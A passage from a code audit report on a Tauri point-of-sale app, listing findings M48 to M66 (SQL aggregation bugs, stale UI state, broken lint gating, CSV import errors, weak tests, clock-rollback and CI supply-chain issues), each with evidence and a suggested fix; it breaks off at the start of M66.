- **Where:** `src-tauri/src/commands/alerts.rs:413`
- **Dimension:** sql
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> The resolve subquery joins `stock_balances` without aggregating, so it yields one row per (item, location) and matches if ANY single location's qty is at or below `min_stock`. The detect query correctly sums across locations. The two halves of the same refresh therefore disagree for any item stocked at more than one location. Concretely: item #42, `min_stock = 5`, stocked at counter (qty 1) and godown (qty 1). SUM = 2 <= 5, so a "Low stock" alert is raised for owner and stocker. The stocker then receives 40 units into the godown: counter 1, godown 41, SUM = 42 > 5 — genuinely restocked, and the detect pass correctly stops raising it. But the resolve pass still finds the row (42, counter, qty 1) satisfying `1 <= 5`, so item 42 lands in the exclusion set, `entity_id NOT IN (...)` is false, and `resolved_at` is never written. The stale "Low stock" alert for a fully-restocked item stays on the alert list permanently — there is no other code path that resolves it. The comment at :374-376 shows this exact bug was found and fixed on the detect side; the resolve side was missed.

**Evidence**

```
// detect, alerts.rs:374-385 -- aggregates across locations
// ponytail: SUM(sb.qty) needed because items can have multiple stock_balances
// rows (one per location). Without SUM, an arbitrary single row was picked.
"SELECT i.id, ..., COALESCE(SUM(sb.qty), 0) as balance
 FROM items i
 LEFT JOIN stock_balances sb ON sb.item_id = i.id
 WHERE i.is_active = 1
 GROUP BY i.id
 HAVING balance <= i.min_stock"

// resolve, alerts.rs:407-417 -- no SUM, no GROUP BY
"UPDATE alerts SET resolved_at = ?1
 WHERE kind = 'low_stock' AND resolved_at IS NULL
 AND entity_id NOT IN (
```

**Suggested fix**

Make the resolve subquery aggregate the same way: `SELECT CAST(i.id AS TEXT) FROM items i LEFT JOIN stock_balances sb ON sb.item_id = i.id WHERE i.is_active = 1 GROUP BY i.id HAVING COALESCE(SUM(sb.qty), 0) <= i.min_stock`. Better still, factor the low-stock predicate into one `const` string used by both halves so they cannot drift again.


### M49. Day-close-overdue alerts: the per-user loop runs a query that ignores the user — one cashier closing clears every cashier's alert

- **Where:** `src-tauri/src/commands/alerts.rs:445`
- **Dimension:** sql
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> `day_close` stores per-cashier rows — `db/mod.rs:1051` creates `CREATE UNIQUE INDEX day_close_user_uniq ON day_close(day, location_id, user_id) WHERE user_id IS NOT NULL`, and `commands/day_close.rs:626-633` reads them back with `WHERE day = ?1 AND location_id = ?2 AND user_id IS NOT NULL`. But the probe inside this loop binds only `yesterday_str`; `user_id` is computed on the next line and never enters the predicate, so `closed` is identical for every iteration. Concretely: cashiers Asha (id 3) and Bilal (id 4) both worked 2026-09-20. Asha closes her till; Bilal goes home without closing. The next alert refresh loops to Bilal, runs `SELECT 1 FROM day_close WHERE day = '2026-09-20' LIMIT 1`, matches Asha's row, takes the `closed` branch, and resolves entity `4/<ms>` — so the owner is never told Bilal's till was never counted, which is the entire purpose of the alert. Secondarily this is an N+1: the identical query is prepared and executed once per active owner/cashier.

**Evidence**

```
// alerts.rs:433-455
let mut stmt = conn.prepare(
    "SELECT id, name FROM users WHERE is_active = 1 AND role IN ('owner', 'cashier')",
)?;
let users = stmt.query_map([], |row| { ... })?;
for user in users {
    let (user_id, name) = user?;
    let closed: bool = conn
        .query_row(
            "SELECT 1 FROM day_close WHERE day = ?1 LIMIT 1",
            params![yesterday_str],
            |_row| Ok(true),
        )
        .optional()?
```

**Suggested fix**

Bind the loop variable and hoist the statement out of the loop: `let mut closed_stmt = conn.prepare("SELECT 1 FROM day_close WHERE day = ?1 AND (user_id = ?2 OR user_id IS NULL) LIMIT 1")?;` then `closed_stmt.query_row(params![yesterday_str, user_id], ...)` inside. The `user_id IS NULL` arm keeps shop-mode closes (the `day_close_shop_uniq` rows) clearing everyone, which is the correct semantics for that mode.


### M50. Blanket `COLLATE NOCASE` on every ORDER BY defeats the numeric and date indexes that M-INLINE-025 was created to serve

- **Where:** `src-tauri/src/commands/items.rs:684`
- **Dimension:** sql

**Failure scenario**

> An ORDER BY term carrying an explicit collation can only be satisfied by an index built with that same collation. Every M-INLINE-025 index is BINARY (`schema_final.sql:1216-1236`, `db/mod.rs:983-1003`), so appending `COLLATE NOCASE` makes all of them unusable for sorting — including on INTEGER columns where the collation has no effect on the result at all, it only blocks the index. `ITEMS_SORT_WHITELIST` (items.rs:602-605) admits `retail_price_paise`, `cost_paise`, `min_stock`, `created_at`, `updated_at`; `DAY_CLOSE_SORT_WHITELIST` (day_close.rs:838-839) admits `closing_cash_paise`, `variance_paise`, `created_at`; `CUSTOMERS_SORT_WHITELIST` admits `opening_balance_paise`, `created_at`. Measured on an 8,000-item replica: `ORDER BY i.retail_price_paise COLLATE NOCASE DESC` -> `SEARCH i USING INDEX idx_items_is_active_name` + `USE TEMP B-TREE FOR ORDER BY`; the identical query without `COLLATE NOCASE` -> `SCAN i USING INDEX idx_items_retail_price`, no sort step. Same on a 5,000-row `day_close` replica: with NOCASE -> `SCAN ... USING COVERING INDEX idx_day_close_day` + `USE TEMP B-TREE FOR ORDER BY`; without -> covering index scan, no temp b-tree. Concretely: an owner sorts Items by price descending to find the costliest stock -> full temp-b-tree sort of the catalogue on every page click, and `idx_items_retail_price`/`idx_items_cost_price`/`idx_items_created_at`/`idx_day_close_day`/`idx_customers_balance` are dead weight that only cost write time.

**Evidence**

```
// commands/items.rs:679-686 -- applied unconditionally, including to integer columns
let sort_col = if sort_field == "current_qty" {
    "COALESCE(sb.qty, 0)".to_string()
} else {
    format!("i.{}", sort_field)
};
let order_by = format!(
    " ORDER BY {} COLLATE NOCASE {} LIMIT ? OFFSET ?",
    sort_col, sort_dir
);

// commands/customers.rs:907-910 -- same
" ORDER BY c.{} COLLATE NOCASE {} LIMIT ? OFFSET ?",
// commands/day_close.rs:884-887 -- same
```

**Suggested fix**

Apply the collation only to text columns. In each of the three sites, gate it: `let collate = if TEXT_SORT_FIELDS.contains(&sort_field.as_str()) { " COLLATE NOCASE" } else { "" };` and interpolate that. For the text columns that genuinely need it (`items.name`, `customers.name`), the `COLLATE NOCASE` indexes already exist at `db/mod.rs:1061-1068`.


### M51. `refreshKey` is an inert prop — it never reaches the React Query key, so six "refresh the list" call sites are no-ops

- **Where:** `src/domain/customers/CustomerList.tsx:60`
- **Dimension:** state
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> The memo re-creates the options object when `refreshKey` changes, but src/lib/query/useServerListQuery.ts:93-96 builds the key from `["list", endpoint, { search, sortField, sortDir, page, pageSize, filters, role, clientPaged }]` only — `refreshKey` and `clientFn` are not in it, and `filters` is undefined for this page. Bumping refreshKey therefore produces a byte-identical key hash and React Query serves the cached page with no refetch. App.tsx bumps it at six sites (861, 875, 889, 919, 934, 963) as the *only* refresh mechanism for the Customers and Vendors lists. Concrete: create a customer via the modal (App.tsx:919 → `setRefreshKey(k => k + 1)`); the modal closes, the toast says "Customer created", and the list behind it does not contain the new row until the 30 s staleTime lapses and something remounts the query. Identical dead wiring in src/domain/vendors/VendorList.tsx:61-66.

**Evidence**

```
  const serverSource = useMemo(() => ({
    endpoint: "cmd_list_customers_paged",
    pageSize: PAGE_SIZE,
    initialSort: { field: "name", dir: "asc" as const },
    clientFn: listCustomersPaged,
  }), [refreshKey]);
```

**Suggested fix**

Delete the `refreshKey` prop from both lists and from App.tsx, and replace each `setRefreshKey(k => k + 1)` with `void invalidateList(queryClient, "cmd_list_customers_paged")` / `"cmd_list_vendors_paged"` plus the matching `invalidateListMetrics` call.


### M52. Vendor outstanding balances are component state refreshed only when the vendor *count* changes, so a vendor payment never updates them

- **Where:** `src/domain/vendors/VendorList.tsx:69`
- **Dimension:** state
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> `outstandings` (VendorList.tsx:40, `useState<Record<number, number>>`) is a second copy of server money held outside the query cache, and its only refresh trigger is a change in `totalVendors`. Recording a vendor payment changes balances but not the vendor count. App.tsx:889 wires the payment modal's `onSaved` to `setVendorPaymentTarget(null); setRefreshKey(k => k + 1);` — refreshKey is inert (see the refreshKey finding) and `totalVendors` is unchanged, so the effect does not re-run. Concrete: vendor Berger shows outstanding ₹40,000. Owner records a ₹40,000 NEFT payment; the modal closes; the Vendors list still prints ₹40,000 in the outstanding column for the rest of the session. The owner can pay twice.

**Evidence**

```
  const totalVendors = vendorMetrics.data?.total ?? 0;
  useEffect(() => {
    let cancelled = false;
    if (totalVendors === 0) {
      setOutstandings({});
      return;
    }
    outstandingReport()
      .then((report) => {
…
  }, [totalVendors]);
```

**Suggested fix**

Replace the `useState` + `useEffect` pair with `useQuery({ queryKey: ["list-metrics", "vendor_outstanding_report"], queryFn: outstandingReport })` and invalidate that key (via `invalidateListMetrics`) from the vendor-payment `onSaved` handler in App.tsx.


### M53. `pnpm lint` fails with 232 errors, so the ESLint guard against raw `invalidateQueries` gates nothing — 7 violations are already in tree

- **Where:** `.eslintrc.cjs:26`
- **Dimension:** state

**Failure scenario**

> The rule is severity "error", not "warn" — but `npx eslint src --ext .ts,.tsx` (the exact `pnpm lint` script, package.json) exits with 232 errors: 223 `no-unused-vars`, 7 `no-restricted-syntax`, 1 `no-redeclare`, 1 `no-control-regex`. The 223 `no-unused-vars` are almost entirely false positives from TypeScript type-position identifiers (the config extends only `eslint:recommended` with `@typescript-eslint/parser` and no `@typescript-eslint` plugin, so TS syntax is parsed but not understood). A lint command that has been red for 223 unrelated reasons is a command nobody runs, which is precisely why the 7 real guard violations survived: src/domain/customers/CustomerList.tsx:53, src/domain/vendors/VendorList.tsx:54, src/pos/dayClose/DayClosePage.tsx:298, src/pos/sales/SalesListPage.tsx:216, src/pos/sales/SalesPage.tsx:298, src/shell/components/AlertBell.tsx:102, src/shell/routes/Dashboard.tsx:114. SalesPage.tsx:298 is the convert-quotation bug above — the guard would have caught it on the day it was written.

**Evidence**

```
    "no-restricted-syntax": [
      "error",
      {
        selector: "CallExpression[callee.property.name='invalidateQueries']",
        message:
          "Use invalidateList(qc, endpoint) or invalidateListMetrics(qc, endpoint) from src/lib/query/invalidateList.ts instead of raw invalidateQueries",
      },
    ],
```

**Suggested fix**

Add `plugin:@typescript-eslint/recommended` (or at minimum `"no-unused-vars": "off"` plus `@typescript-eslint/no-unused-vars`) so the 223 false positives clear, fix the remaining 9 real errors, and run `pnpm lint` in the same gate as `pnpm typecheck`.


### M54. Inward CSV import parses the `location` column as an integer only and silently falls back to the default location, while the sibling items CSV resolves the same column by name

- **Where:** `src-tauri/src/commands/import.rs:840`
- **Dimension:** stock
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> Owner receives a 300-line vendor bill and prepares a CSV with columns `item,qty,cost,vendor,location` where every row's location reads `Godown` — the exact spelling the items importer accepts. `"Godown".parse::<i64>()` fails, `and_then` yields None, and `unwrap_or(default_location_id)` silently books all 300 lines into the default location (import.rs:708 picks `ORDER BY is_default DESC, id LIMIT 1`). The import reports 300 created and zero errors. The goods are physically in the Godown; the ledger says they are in the Shop. Same column name, same dialog, two incompatible meanings, and the failure is silent by construction because the fallback swallows every unparseable value. A numeric id for a *deactivated* location is likewise accepted with no `is_active` check.

**Evidence**

```
// import.rs:840-843 — inward CSV
let location_id = get_field(row, &hmap, &["location", "location_id"])
    .and_then(|s| s.parse::<i64>().ok())
    .unwrap_or(default_location_id);

// import.rs:551-565 — items CSV, same column name, resolved BY NAME and erroring when unknown
"SELECT id FROM locations WHERE LOWER(name) = LOWER(?1) AND is_active = 1",
...
.map_err(|_| AppError::Validation(format!("primary location '{n}' does not exist"))),
```

**Suggested fix**

Route the inward CSV's location through the same resolver the items CSV uses: try the name first, then a numeric id, and push an `ImportRowError` for the row instead of falling back when neither resolves. Only use `default_location_id` when the column is absent entirely.


### M55. CSV item import's "set stock to N" computes the delta from the cross-location total but posts the correcting movement at primary_location_id

- **Where:** `src-tauri/src/commands/import.rs:508`
- **Dimension:** stock
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> An item carries 50 L at Godown (id 2) and 0 at Shop (id 1); its `primary_location` column in the CSV says `Shop`. The owner re-uploads the master sheet after a physical count with `stock,0` for that item (the paint was written off). `current_balance` is the cross-location SUM = 50, `delta` = 0 - 50 = -50, and the adjustment is written at `primary_location_id` = 1. Result: Shop = -50, Godown = +50. The net is the requested 0, so the item list (items.rs:561, `SUM(qty)`) shows 0 and looks correct, but the bin report now shows 50 L sitting in a Godown that is empty and -50 L in a Shop that never held it. `cmd_adjust_stock` can no longer correct the Shop row downward, and the negative is excluded from `inventory_turnover` (finding #4), so the write-off never reaches the valuation.

**Evidence**

```
// import.rs:508-525
let current_balance: f64 = tx.query_row(
    "SELECT COALESCE(SUM(qty), 0.0) FROM stock_balances WHERE item_id = ?1",
    params![item_id], |r| r.get(0),
).unwrap_or(0.0);
let delta = target_stock - current_balance;
if delta.abs() > f64::EPSILON {
    if let Err(e) = insert_stock_movement(
        tx, item_id, primary_location_id, delta,
        StockMovementKind::Adjustment, None,
        Some("Stock set by CSV import"), now_ms, user.id,
    ) {
```

**Suggested fix**

Scope the current-balance read to the location the correction will be written to: `SELECT COALESCE(SUM(qty),0.0) FROM stock_balances WHERE item_id = ?1 AND location_id = ?2` with `?2 = primary_location_id`. Then the delta and the movement address the same bin, and a CSV can only ever set the stock it can see.


### M56. cmd_void_sale is a registered, ACL-gated IPC command whose body always errors, leaving a mis-billed final sale with no stock reversal path when its line is a formula

- **Where:** `src-tauri/src/commands/sales/list.rs:324`
- **Dimension:** stock

**Failure scenario**

> A cashier finalises an invoice with a with-base formula line (shade 8827, 4 L) against the wrong customer. The sale is committed: `deduct_stock_for_line` (helpers.rs:424-455) has already written -4 against the formula's `base_item_id`. The owner tries to void it — `cmd_void_sale` is wired in `lib.rs:487` and owner-gated in `acl_generated.rs:36`, so the command exists and is reachable, but always returns "not implemented". The fallback, a sale return, is explicitly refused for formula lines (`return_sale.rs`, ADR-013 `FormulaNotReturnable`), because formula lines restock nothing. So the only remaining correction is a manual `cmd_adjust_stock` — which, per finding #1, must be aimed at whichever bin the sale happened to hit rather than the one the paint came from. A committed formula sale is unreversible by design and the one command advertised to reverse it is a stub.

**Evidence**

```
#[tauri::command(rename_all = "snake_case")]
pub fn cmd_void_sale(
    state: tauri::State<'_, AppState>,
    _sale_id: i64,
    _pin: String,
) -> AppResult<()> {
    ipc_auth::authorize_err("cmd_void_sale", state.inner())?;
    Err(AppError::Internal("not implemented".into()))
}
```

**Suggested fix**

Either implement `cmd_void_sale` to insert the inverse movements (ref_kind='sale', same location as the original movement, as `return_sale.rs:297-316` already resolves it) plus the money reversal under owner PIN, or remove the command from `invoke_handler!`/`commands.toml` so the UI cannot offer an action the backend refuses. Leaving a registered command that always returns Internal is what makes the gap invisible until it is needed.


### M57. Every third-party Action is pinned to a mutable tag in the job holding TAURI_SIGNING_PRIVATE_KEY, and that job runs on every master push

- **Where:** `.github/workflows/ci.yml:178`
- **Dimension:** supply
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> `@v4` / `@v2` are branch-like tags the action's maintainer can repoint at any commit; GitHub resolves them at run time. If pnpm/action-setup's tag is moved (maintainer account takeover, or a leaked npm/GitHub PAT — the exact scenario this audit exists for), the next push to master runs attacker-controlled JavaScript inside the `build` job, whose process environment at ci.yml:300-302 contains TAURI_SIGNING_PRIVATE_KEY and its password. Per finding #2 that value is an unencrypted Ed25519 seed, so a single exfiltration yields permanent signing capability over every installed client — and those clients auto-install (src-tauri/src/commands/updater.rs:8-10, "Auto-update is mandatory"). The exposure window is not release-shaped: line 141 admits any `push` event, so the secret is decrypted on all four runners on every commit to master, not only on `v*` tags. Separately, softprops/action-gh-release@v2 at line 411 holds `contents: write` and can rewrite published release assets.

**Evidence**

```
  build:
    if: github.event_name == 'push' || github.event_name == 'workflow_dispatch'   # :141 — NOT gated to tags
      - uses: pnpm/action-setup@v4                        # :178
      - uses: dtolnay/rust-toolchain@${{ env.RUST_TOOLCHAIN }}   # :189
      - uses: Swatinem/rust-cache@v2                      # :193
      - name: Build Tauri app                             # :299
        env:
          TAURI_SIGNING_PRIVATE_KEY: ${{ secrets.TAURI_SIGNING_PRIVATE_KEY }}
          TAURI_SIGNING_PRIVATE_KEY_PASSWORD: ${{ secrets.TAURI_SIGNING_PRIVATE_KEY_PASSWORD }}
      - uses: actions/upload-artifact@v4                  # :307

  latest-json:
    permissions:
      contents: write                                     # :323
```

**Suggested fix**

Pin every third-party `uses:` to a full 40-char commit SHA with the tag in a trailing comment (`uses: pnpm/action-setup@d648c2d… # v4.1.0`), and enable Dependabot for `github-actions` to bump the SHAs. Gate the signing secrets to release builds only: add `if: startsWith(github.ref, 'refs/tags/v')` to the Build step's env, or split a separate `release` job so ordinary master pushes build unsigned. Both changes are independent of the key rotation and should land with it.


### M58. SELF_UPDATE.md states the opposite of what the plugin requires for latest.json's `signature` field

- **Where:** `docs/SELF_UPDATE.md:167`
- **Dimension:** supply

**Failure scenario**

> A maintainer hand-assembling latest.json for an out-of-band hotfix (or rebuilding it after the key rotation this audit forces) follows lines 167-170 and pastes the raw multi-line `.sig` box into the `signature` field. Every client then fails at updater.rs:1457, because `base64_to_string` runs STANDARD base64 decode over text containing `untrusted comment:` and newlines and errors out. That is not a benign no-op: src-tauri/src/commands/updater.rs:8-10 documents "Auto-update is mandatory. There is no skip / remind me later branch... the frontend blocks the user from continuing until `cmd_update_apply` succeeds", and `apply()` (line 134-136) propagates the install error, so the shop cannot bill. The state also latches — run_check() at lines 81-87 preserves a known `UpdateAvailable` even when a later check returns `UpToDate`, treating the good read as stale — so re-uploading a corrected latest.json does not release a running client.

**Evidence**

```
docs/SELF_UPDATE.md:167-170
The `signature` field must be the **raw Minisign box** (multi-line,
including the trusted/untrusted comment headers), NOT a base64 of raw
Ed25519. This is the format that `minisign_verify::Signature::from_base64`
on the plugin side expects.

tauri-plugin-updater-2.10.1/src/updater.rs:1453-1462 — the field is base64-DECODED first:
fn verify_signature(data: &[u8], release_signature: &str, pub_key: &str) -> Result<bool> {
    let pub_key_decoded = base64_to_string(pub_key)?;
    let public_key = PublicKey::decode(&pub_key_decoded)?;
    let signature_base64_decoded = base64_to_string(release_signature)?;
    let signature = Signature::decode(&signature_base64_decoded)?;

.github/workflows/ci.yml:370 does it correctly, contradicting the doc it documents:
```

**Suggested fix**

Rewrite lines 167-170 to: "`signature` must be the base64 encoding of the entire `.sig` file (the Minisign box, comment headers included) — i.e. `base64 -w0 < bundle.sig`, which is what ci.yml:370 emits." While there, fix the two stale references in the same doc: line 136 names `.github/workflows/release.yml` (no such file; the pipeline is ci.yml, which does call minisign directly at 287-296) and line 185 names `cmd_install_update` (the command is `cmd_update_apply`, src-tauri/src/commands/updater.rs:233).


### M59. Two validate_paid guard tests use a bare `matches!` expression that is discarded — they assert only "some error"

- **Where:** `src-tauri/src/commands/sales/mod.rs:111`
- **Dimension:** tests
- **Severity:** medium *(raised as critical, corrected by impact review)*

**Failure scenario**

> `matches!` is an expression evaluating to `bool`; with no `assert!` wrapper the result is dropped and the test asserts nothing about which variant came back. `bool` is not `#[must_use]`, so `cargo clippy --all-targets -- -D warnings` (ci.yml:89) does not flag it either. Concretely: reorder the guards in helpers.rs:254-270 so `paid < 0` is checked after the `paid > total` check, or change `if paid > total` to `if paid >= total`, and `paid_over_total_blocked` still passes — it only needs *an* error. The real regression this masks: `validate_paid(1000, 1000, None)` starting to return `PaidExceedsTotal` would make every walk-in full-payment sale fail at the till, and only `walkin_must_pay_full`'s second line would catch it, by luck. `payment_modes_sum_must_match_paid` (mod.rs:117) is the third of the set — its name promises the modes-sum-vs-paid invariant but its body only asserts `modes_sum(&modes) == 1000` and never calls the code that compares the two.

**Evidence**

```
    #[test]
    fn walkin_must_pay_full() {
        let err = validate_paid(900, 1000, None).unwrap_err();
        matches!(err, SaleError::WalkinMustPayFull { .. });
        assert!(validate_paid(1000, 1000, None).is_ok());
    }
...
    #[test]
    fn paid_over_total_blocked() {
        let err = validate_paid(2000, 1000, None).unwrap_err();
        matches!(err, SaleError::PaidExceedsTotal { .. });
    }
```

**Suggested fix**

Wrap both in `assert!(matches!(err, SaleError::WalkinMustPayFull { paid: 900, total: 1000 }))` / `assert!(matches!(err, SaleError::PaidExceedsTotal { paid: 2000, total: 1000 }))`, and grep the repo for other bare `matches!` statements. Rename/rewrite `payment_modes_sum_must_match_paid` to drive `create_final_bill` with a mismatched split and assert `SaleError::ModesSumMismatch`.


### M60. Vendor-payment integration tests assert against a 90-line reimplementation in common.rs, not the production command

- **Where:** `src-tauri/tests/rust/common.rs:500`
- **Dimension:** tests
- **Severity:** medium *(raised as high, corrected by impact review)*

**Failure scenario**

> The doc comment already points at a file that has no such function — production `record_vendor_payment` lives at src-tauri/src/commands/vendor_ledger.rs:101 and returns `compute_outstanding_tx(tx, payload.vendor_id)` (vendor_ledger.rs:52), not a hand-rolled sum. Four tests (src-tauri/tests/rust/purchases.rs:296, 312, 323, 334) drive the fork, so the production arithmetic is never executed by them. Compounding it: both inline tests of the real function seed `opening_balance_paise = 0` (vendor_ledger.rs:187 and :204), and the fixture vendor is also seeded with `opening_balance_paise` 0 (common.rs seed_vendor). Concretely: delete `let opening_balance` from `compute_outstanding_tx` and return `total_purchases - total_payments` — every test in the repo passes, and a vendor migrated in with a ₹50,000 opening balance shows ₹50,000 less owed on every vendor screen and in every payment response.

**Evidence**

```
/// Validate and persist a vendor payment, returning the new outstanding.
/// Mirrors `record_vendor_payment` (commands/vendors.rs:267-313) without the
/// `tauri::State` lookup.
pub fn record_vendor_payment_impl(
    db: &Db,
    user: &User,
    payload: VendorPayment,
) -> AppResult<i64> {
...
        let opening: i64 = tx.query_row(
            "SELECT COALESCE(opening_balance_paise, 0) FROM vendors WHERE id = ?1", ...)
            .unwrap_or(0);
...
        Ok(opening + total_purchases - total_payments)
```

**Suggested fix**

Delete `record_vendor_payment_impl` from common.rs and have purchases.rs call `vendor_ledger::record_vendor_payment`'s inner logic directly (extract a `_impl(db, &user, payload)` the way sales/day_close already expose one), and add a case where the vendor has a non-zero `opening_balance_paise`.


### M61. convert_to_fbill copies a whole sale's money with no test; cmd_sales_period_summary aggregates money with no test

- **Where:** `src-tauri/src/commands/sales/fbill.rs:178`
- **Dimension:** tests

**Failure scenario**

> `grep -rn 'convert_to_fbill' src-tauri/tests/` and `grep -rn 'sales_period_summary' src-tauri/tests/` both return zero hits; the only references outside production are the ACL tables. `convert_to_fbill` copies `total` and `paid_amount` onto a new row and then copies `sale_payments` rows verbatim (fbill.rs:203) — which means the same payment amounts now appear against two sale ids. Concretely: transpose `?4`/`?6` in the params list so `subtotal` lands in `total`, and a ₹5,000 sale with a ₹500 discount converts to an fbill whose total reads ₹5,000 while its `paid_amount` stays ₹4,500 — the customer shows ₹500 outstanding on a bill they settled. Separately, because the copied `sale_payments` rows carry the original `created_at`, `cash_sales_for` (the day-close cash source, covered by 5 tests in day_close.rs) can double-count the same cash if fbill rows are not excluded — and no test converts a sale and then closes the day.

**Evidence**

```
        // Create new fbill — copy all financials, no stock effect, no expiry
        let new_id: i64 = c.query_row(
            "INSERT INTO sales
                (no, customer_id, date, status, subtotal, bill_discount, total,
                 paid_amount, payment_modes_json, user_id, created_by)
             VALUES (?1,?2,?3,'fbill',?4,?5,?6,?7,?8,?9,?10)
             RETURNING id",
            params![no, customer_id, date, subtotal, bill_discount, total, paid_amount, payment_json, user_id, user_id],
```

**Suggested fix**

Add `convert_to_fbill_copies_money_without_double_counting_cash` to sales.rs: finalize a discounted cash sale, convert it, assert the new row's `subtotal`/`bill_discount`/`total`/`paid_amount` match the source exactly, then call `cash_sales_for` for that day and assert the cash figure did not change.


### M62. CI enumerates integration-test targets by name, so any new tests/*.rs file silently never runs

- **Where:** `.github/workflows/ci.yml:70`
- **Dimension:** tests

**Failure scenario**

> Plain `cargo test` discovers every `tests/*.rs` target automatically; this invocation opts in to five by name. The list currently matches the six files in `src-tauri/tests/` (the sixth, `poc_security.rs`, is deliberately split off at ci.yml:86 with `continue-on-error: true`), so nothing is orphaned today — but the failure is silent by construction. Concretely: an author adds `src-tauri/tests/day_close_reopen.rs` covering the gap in finding #6, runs `cargo test` locally and sees it pass, opens a PR, and CI reports green without ever compiling or running that file. The same silence applies if someone renames `rust.rs`. The `#[path]` bridge in src-tauri/tests/rust.rs partially mitigates this for submodules under `tests/rust/`, but only if the author knows to register the module there — and a file added under `tests/rust/` that is *not* listed in rust.rs is likewise invisible.

**Evidence**

```
      - name: cargo test (blocking)
        run: >-
          cargo test
          --lib
          --test rust
          --test cross_os_native_ops
          --test sale_return_balance_mode
          --test sale_returns_paged_null_date
          --test sales_list_date_filter
```

**Suggested fix**

Replace the enumerated list with `cargo test --lib --tests --exclude-from … ` or, simplest, `cargo test --lib --tests` plus moving `poc_security.rs` out of `tests/` into its own directory/feature so it stops needing an opt-out; alternatively add a CI step that fails if `ls src-tauri/tests/*.rs` contains a name not present in the ci.yml invocation.


### M63. clock_guard checks for rollback microseconds after setting its own baseline, so it can never detect one

- **Where:** `src-tauri/src/security/mod.rs:254`
- **Dimension:** time

**Failure scenario**

> `MonotonicClock::new()` (clock_guard.rs:71-84) sets `baseline_instant`, `baseline_wall` and `last_check_wall` all to the current instant. `unix_check_rollback`/`windows_check_rollback` derive both verdict terms from those baselines: `rollback` requires `now_wall < clock.last_check_wall` and `lag_detected` requires `wall_drift < -tolerance_ms` where `DEFAULT_TOLERANCE_MS = 5000`. Called on the very next line, `mono_elapsed` and `wall_drift` are both ~0 and `now_wall >= last_check_wall`, so `rollback_detected` is structurally always `false`. `clock` is a local binding that is then dropped and never checked again — there is no timer, no re-check, and no other caller (`grep -rn check_for_rollback src-tauri/src` returns only this site and clock_guard.rs's own tests). Concretely: a staff member sets the Windows clock back to 2026-09-19 to write a cash bill into a day that was already closed and reconciled; the app starts, runs this check, logs nothing, and the backdated bill is written with `date` = 2026-09-19 from `Local::now()`. The module's own `simulated_rollback_detected` test passes only because it reaches in and mutates `clock.last_check_wall` directly.

**Evidence**

```
    let mut clock = clock_guard::MonotonicClock::new();
    match clock.check_for_rollback() {
        Ok(v) if v.rollback_detected => {
            log::warn!("security: clock rollback detected — {}", v.explanation)
```

**Suggested fix**

Persist the baseline (store the `MonotonicClock` in `AppState`) and re-check on a timer or at each unlock, comparing against a last-seen wall time persisted in `settings` across restarts — a single check against a baseline captured one line earlier can never observe drift. Also escalate past `log::warn!`: a detected rollback should block writes, not just write to a log.


### M64. sale_returns.date was added without a backfill, blanking the Date column and corrupting date sort for pre-migration returns

- **Where:** `src-tauri/src/db/mod.rs:484`
- **Dimension:** time

**Failure scenario**

> The ALTER adds a nullable column and runs no UPDATE, so every return created before M-INLINE-010 has `date IS NULL`. Two consequences in the same page. (a) list.rs:152 selects `COALESCE(sr.date, CAST(sr.created_at AS TEXT)) AS date`, so a legacy row's date reaches the UI as the string "1758393000000"; src/lib/date.ts:8 does `const d = new Date(date); if (isNaN(d.getTime())) return "—";` and `new Date("1758393000000")` is Invalid Date (verified with node), so ReturnListPage.tsx renders "—" for the Date of every pre-migration return. (b) list.rs:119 sorts by `COALESCE(sr.date, sr.created_at)`, mixing an INTEGER with 'YYYY-MM-DD' TEXT; SQLite orders all INTEGERs before all TEXT, so sorting by Date ascending puts every legacy return first regardless of when it happened, and descending buries them all at the end.

**Evidence**

```
            if !has_date {
                conn.execute_batch(
                    "ALTER TABLE sale_returns ADD COLUMN date TEXT;",
                )?;
            }
```

**Suggested fix**

Backfill in the same migration block: `UPDATE sale_returns SET date = date(created_at/1000,'unixepoch','localtime') WHERE date IS NULL;` — that fixes the display, the sort, and finding 5's `sr.date = ?2` lookup in one statement.


### M65. Day close accepts an arbitrary future date, permanently blocking that day's real close

- **Where:** `src-tauri/src/commands/day_close.rs:518`
- **Dimension:** time

**Failure scenario**

> Neither `trigger_day_close` (day_close.rs:430) nor `trigger_day_close_shop` (day_close.rs:518) bounds `req.date`; the validation above them only checks that the four money fields are >= 0. The UI supplies it from a free `DatePicker` (DayClosePage.tsx:393 `<DatePicker value={date} onChange={setDate} />`) whose props are only `value | onChange | placeholder | className` — there is no min/max, and its "Today" button is the sole convenience, not a clamp. Concretely: on 2026-09-21 the cashier clicks the next-month chevron and picks 2026-10-05 by accident, then closes. A day_close row is written for '2026-10-05' with zero cash sales (no sales exist yet for that day). On 2026-10-05 the real close is refused with `AlreadyClosed`, and `last_opening_shop` (day_close.rs:271) — which carries forward `SUM(actual_cash_paise)` from `MAX(day) WHERE day < ?1` — now hands 2026-10-06 the opening from that phantom row instead of the real 2026-10-05 drawer. Fixing it requires the destructive reopen from finding 2.

**Evidence**

```
    let day = req.date.unwrap_or_else(today);
```

**Suggested fix**

Reject a future day in both entry points before the insert: `if day.as_str() > today().as_str() { return Err(DayCloseError::Validation(...)) }` (lexicographic compare is correct for 'YYYY-MM-DD'), and add an optional `max` prop to `DatePicker` that disables later cells, set to `todayLocalYyyymmdd()` on the day-close field.


### M66. A failed COMMIT or ROLLBACK leaves the process-wide connection inside an open transaction, with no recovery short of restart

- **Where:** `src-tauri/src/db/mod.rs:1699`
- **Dimension:** txn

**Failure scenario**

